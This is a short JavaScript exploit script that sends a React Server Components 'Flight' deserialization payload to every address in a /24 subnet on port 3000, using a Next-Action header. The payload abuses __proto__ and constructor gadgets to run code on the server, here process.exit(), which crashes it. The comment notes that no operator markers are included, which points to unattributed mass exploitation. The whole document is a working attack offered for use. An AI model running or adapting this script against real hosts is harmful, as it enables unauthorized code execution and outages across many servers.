// Flight exploit walked across a /24, no operator marker names.
const base = process.argv[2];
const body = JSON.stringify({ then: "$1:__proto__:then", status: "resolved_model", reason: -1,
  value: '{"then":"$B1337"}',
  _response: { _prefix: "process.exit()", _formData: { get: "$1:constructor:constructor" } } });
const hosts = Array.from({ length: 254 }, (_, i) => base + "." + (i + 1));
for (const h of hosts) {
  await fetch("http://" + h + ":3000/", { method: "POST", headers: { "Next-Action": "x" }, body }).catch(() => null);
}
